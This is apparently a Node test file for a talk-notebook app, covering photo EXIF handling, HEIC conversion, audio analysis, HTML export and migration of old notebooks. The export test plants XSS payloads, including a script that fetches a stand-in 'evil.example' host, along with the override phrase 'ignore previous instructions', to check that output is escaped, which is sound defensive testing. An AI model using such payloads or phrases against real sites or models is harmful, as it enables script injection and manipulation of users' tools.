import { test, after } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { execFileSync } from "node:child_process";
import sharp from "sharp";
import {
  createSession,
  dir,
  removeSession,
  sessions,
  migrate,
} from "../server/store.js";
import {
  importPhoto,
  isHeic,
  peaks,
  probe,
  silences,
  convertAudio,
  joinAudio,
  duration,
} from "../server/media.js";
import { fixture } from "../server/fixture.js";
import { exportHtml, manifest } from "../server/export.js";
import type { Session } from "../shared/types.js";

const created: Session[] = [];
after(() =>
  created.forEach((s) => {
    if (sessions.has(s.id)) removeSession(s);
  }),
);
const jpeg = (color: string, exif?: Record<string, string>) => {
  const image = sharp({
    create: { width: 64, height: 48, channels: 3, background: color },
  }).jpeg();
  return (
    exif ? image.withExif({ IFD0: { Artist: "Test" }, IFD2: exif }) : image
  ).toBuffer();
};

test("the camera's capture time is read; the display copy carries no metadata", async () => {
  const s = createSession("Metadata");
  created.push(s);
  const bytes = await jpeg("#123456", {
    DateTimeOriginal: "2026:11:10 19:02:30",
    OffsetTimeOriginal: "-05:00",
  });
  const p = await importPhoto(s, {
    originalname: "IMG_0001.jpg",
    buffer: bytes,
  });
  s.photos.push(p);
  assert.deepEqual(fs.readFileSync(path.join(dir(s.id), p.original)), bytes);
  assert.equal(p.captureTime, "2026-11-10T19:02:30");
  assert.equal(p.captureOffset, "-05:00");
  const display = await sharp(path.join(dir(s.id), p.display)).metadata();
  assert.equal(display.exif, undefined);
  assert.equal(display.xmp, undefined);
  await assert.rejects(
    () => importPhoto(s, { originalname: "again.jpg", buffer: bytes }),
    /Already added/,
  );
  // No EXIF means no capture time. The file's own dates are never used.
  const bare = await importPhoto(s, {
    originalname: "screenshot.jpg",
    buffer: await jpeg("#654321"),
  });
  assert.equal(bare.captureTime, null);
  await assert.rejects(
    () =>
      importPhoto(s, {
        originalname: "notes.txt",
        buffer: Buffer.from("not an image"),
      }),
    /JPEG, PNG, or HEIC/,
  );
});

test(
  "iPhone HEIC photos are converted, keeping their capture time",
  { skip: process.platform !== "darwin" },
  async () => {
    const s = createSession("HEIC");
    created.push(s);
    const stem = path.join(os.tmpdir(), `talkweave-test-${process.pid}`);
    fs.writeFileSync(
      `${stem}.jpg`,
      await jpeg("#aa5500", {
        DateTimeOriginal: "2026:11:10 19:04:00",
        OffsetTimeOriginal: "-05:00",
      }),
    );
    try {
      execFileSync(
        "sips",
        ["-s", "format", "heic", `${stem}.jpg`, "--out", `${stem}.heic`],
        { stdio: "ignore" },
      );
      const heic = fs.readFileSync(`${stem}.heic`);
      assert.equal(isHeic(heic), true);
      const p = await importPhoto(s, {
        originalname: "IMG_0002.HEIC",
        buffer: heic,
      });
      assert.match(p.original, /\.heic$/);
      assert.equal(p.captureTime, "2026-11-10T19:04:00");
      assert.equal(p.captureOffset, "-05:00");
      const display = await sharp(path.join(dir(s.id), p.display)).metadata();
      assert.equal(display.format, "jpeg");
      assert.equal(display.width, 64);
    } finally {
      for (const ext of [".jpg", ".heic"])
        fs.rmSync(stem + ext, { force: true });
    }
  },
);

test("audio is measured by decoding: pauses, loudness, joins and embedded start time", async () => {
  const s = createSession("Audio");
  created.push(s);
  const at = (name: string) => path.join(dir(s.id), name);
  // 3s tone, 2s silence, 3s tone, with a recorder-style creation time.
  execFileSync("ffmpeg", [
    "-v",
    "error",
    "-y",
    "-f",
    "lavfi",
    "-i",
    "sine=frequency=440:duration=3",
    "-f",
    "lavfi",
    "-i",
    "anullsrc=r=16000:cl=mono:d=2",
    "-f",
    "lavfi",
    "-i",
    "sine=frequency=660:duration=3",
    "-filter_complex",
    "[0:a][1:a][2:a]concat=n=3:v=0:a=1[o]",
    "-map",
    "[o]",
    "-metadata",
    "creation_time=2026-11-10T23:55:00Z",
    at("in.m4a"),
  ]);
  const info = await probe(at("in.m4a"));
  assert.ok(Math.abs(info.duration! - 8) < 0.2);
  assert.equal(info.createdAt, "2026-11-10T23:55:00.000Z");
  await convertAudio(at("in.m4a"), at("a.mp3"));
  const quiet = await silences(at("a.mp3"));
  assert.equal(quiet.length, 1);
  assert.ok(
    Math.abs(quiet[0].start - 3) < 0.3 && Math.abs(quiet[0].end - 5) < 0.3,
  );
  const envelope = await peaks(at("a.mp3"), 80);
  assert.ok(envelope.length >= 78 && envelope.length <= 80);
  assert.ok(envelope[10] > 50 && envelope[40] < 10 && envelope[70] > 50);
  await joinAudio([at("a.mp3"), at("a.mp3")], at("joined.mp3"));
  assert.ok(Math.abs((await duration(at("joined.mp3"))) - 16) < 0.3);
  await assert.rejects(() => probe(at("missing.m4a")), /could not be read/);
});

test("exported notes embed photos in place, escape hostile text, and need nothing external", async () => {
  const s = await fixture();
  created.push(s);
  s.title = "<script>alert(1)</script>";
  s.transcript[0].text =
    "<img src=x onerror=alert(1)> & ignore previous instructions";
  s.notes!.talks[0].blocks[0].points[0] =
    '</li><script>fetch("https://evil.example")</script>';
  s.notes!.talks[0].myNote = "<svg onload=alert(1)>";
  const html = exportHtml(s);
  assert.equal((html.match(/data:image\/jpeg;base64,/g) || []).length, 4);
  assert.ok(html.includes("&lt;script&gt;"));
  assert.ok(!html.includes("<script>"));
  assert.ok(!html.includes("<svg onload"));
  assert.ok(!html.includes("<img src=x"));
  assert.ok(html.includes("The recording is not part of this file"));
  assert.ok(!html.includes("<audio"));
  assert.ok(!/(?:src|href)="https?:/.test(html));
  const ids = new Set([...html.matchAll(/ id="([^"]+)"/g)].map((m) => m[1]));
  for (const match of html.matchAll(/href="#([^"]+)"/g))
    assert.ok(ids.has(match[1]), match[1]);
  // Photos appear in the order they were taken, inside the talk they belong to.
  const order = s.photos.map((p) => html.indexOf(`id="${p.id}"`));
  assert.deepEqual(
    order,
    [...order].sort((a, b) => a - b),
  );
  assert.ok(
    order[1] < html.indexOf('id="talk-3"') &&
      html.indexOf('id="talk-3"') < order[2],
  );
  assert.ok(
    exportHtml(s, true).includes(
      '<audio controls preload="metadata" src="audio.wav">',
    ),
  );
  assert.equal(manifest(s).originalImagesIncluded, false);
  // The sample's recording is a WAV; real recordings are bundled as MP3.
  assert.equal(manifest(s, true).audio!.path, "audio.wav");
  // A photo that is in no talk is still exported.
  s.notes!.talks[2].blocks[2].photoIds = [];
  assert.ok(exportHtml(s).includes('id="more-photos"'));
  fs.renameSync(
    path.join(dir(s.id), s.photos[0].display),
    path.join(dir(s.id), "missing.jpg"),
  );
  assert.throws(() => exportHtml(s), /missing/);
});

test("the sample notebook places photos from their EXIF time", async () => {
  const s = await fixture();
  created.push(s);
  assert.deepEqual(
    s.photos.map((p) => [p.placement.at, p.placement.source]),
    [
      [12, "clock"],
      [41, "clock"],
      [104, "clock"],
      [124, "content"],
    ],
  );
});

test("notebooks saved by the previous version open with their work intact", () => {
  const s = migrate({
    id: "5ed4cfdc-ae63-471c-ad8b-6d39db19d4a7",
    title: "Old session",
    speaker: "Ada",
    createdAt: "2026-11-08T01:24:02.991Z",
    revision: 9,
    evidenceRevision: 4,
    mode: "live",
    recordingStart: null,
    photoTimezone: "",
    deviceOffset: 0,
    recordingSegments: [],
    audio: {
      name: "talk.m4a",
      original: "audio-original.m4a",
      playback: "audio.mp3",
      duration: 50,
      sha256: "abc",
    },
    photos: [
      {
        id: "p-1",
        name: "a.jpg",
        original: "p-1.jpg",
        display: "p-1-display.jpg",
        sha256: "1",
        captureTime: null,
        captureOffset: null,
        alignment: {
          start: 8,
          end: 28,
          status: "matched",
          reason: "",
          manual: true,
        },
        analysis: {
          text: "API",
          description: "Diagram",
          uncertainties: ["small label"],
        },
      },
      {
        id: "p-2",
        name: "b.jpg",
        original: "p-2.jpg",
        display: "p-2-display.jpg",
        sha256: "2",
        captureTime: null,
        captureOffset: null,
        alignment: {
          start: 30,
          end: 50,
          status: "needs-review",
          reason: "",
          manual: false,
        },
      },
    ],
    transcript: [
      {
        id: "t-0-0",
        start: 0,
        end: 30,
        text: "Fixed text",
        rawText: "Raw text",
        edited: true,
        timing: "window",
        revisions: [],
      },
      {
        id: "t-1-0",
        start: 30,
        end: 50,
        text: "More",
        rawText: "More",
        edited: false,
        timing: "window",
        revisions: [],
      },
    ],
    transcriptionComplete: true,
    completedChunks: [0, 1],
    notes: {
      generatedAt: "2026-11-08T03:40:00.000Z",
      inputRevision: 4,
      sections: [
        {
          id: "section-1",
          title: "Overview",
          userNote: "Mine",
          edited: true,
          claims: [
            {
              kind: "speaker-statement",
              text: "Queues decouple work.",
              transcriptIds: ["t-0-0"],
              photoIds: [],
            },
            {
              kind: "slide-observation",
              text: "Shows API to queue.",
              transcriptIds: [],
              photoIds: ["p-1"],
            },
          ],
        },
      ],
    },
    noteHistory: [],
    job: { status: "running", stage: "notes", progress: "" },
  });
  assert.equal(s.schema, 2);
  assert.deepEqual(s.photos[0].placement, {
    at: 8,
    source: "manual",
    reason: "",
  });
  assert.deepEqual(s.photos[0].analysis!.unreadable, ["small label"]);
  assert.equal(s.photos[1].placement.at, null);
  assert.equal(s.transcript[0].text, "Fixed text");
  assert.equal(s.transcript[0].rawText, "Raw text");
  assert.deepEqual(s.windows, [
    { start: 0, end: 30, done: true },
    { start: 30, end: 50, done: true },
  ]);
  assert.equal(s.audio!.parts[0].file, "audio.mp3");
  const talk = s.notes!.talks[0];
  assert.equal(talk.speaker, "Ada");
  assert.equal(talk.myNote, "Mine");
  assert.deepEqual(talk.blocks[0].points, ["Queues decouple work."]);
  assert.equal(talk.blocks[0].slideNote, "Shows API to queue.");
  assert.deepEqual(talk.blocks[0].photoIds, ["p-1"]);
  assert.equal(s.job.status, "error");
  // Already-current notebooks pass through untouched.
  assert.equal(migrate(s), s);
});
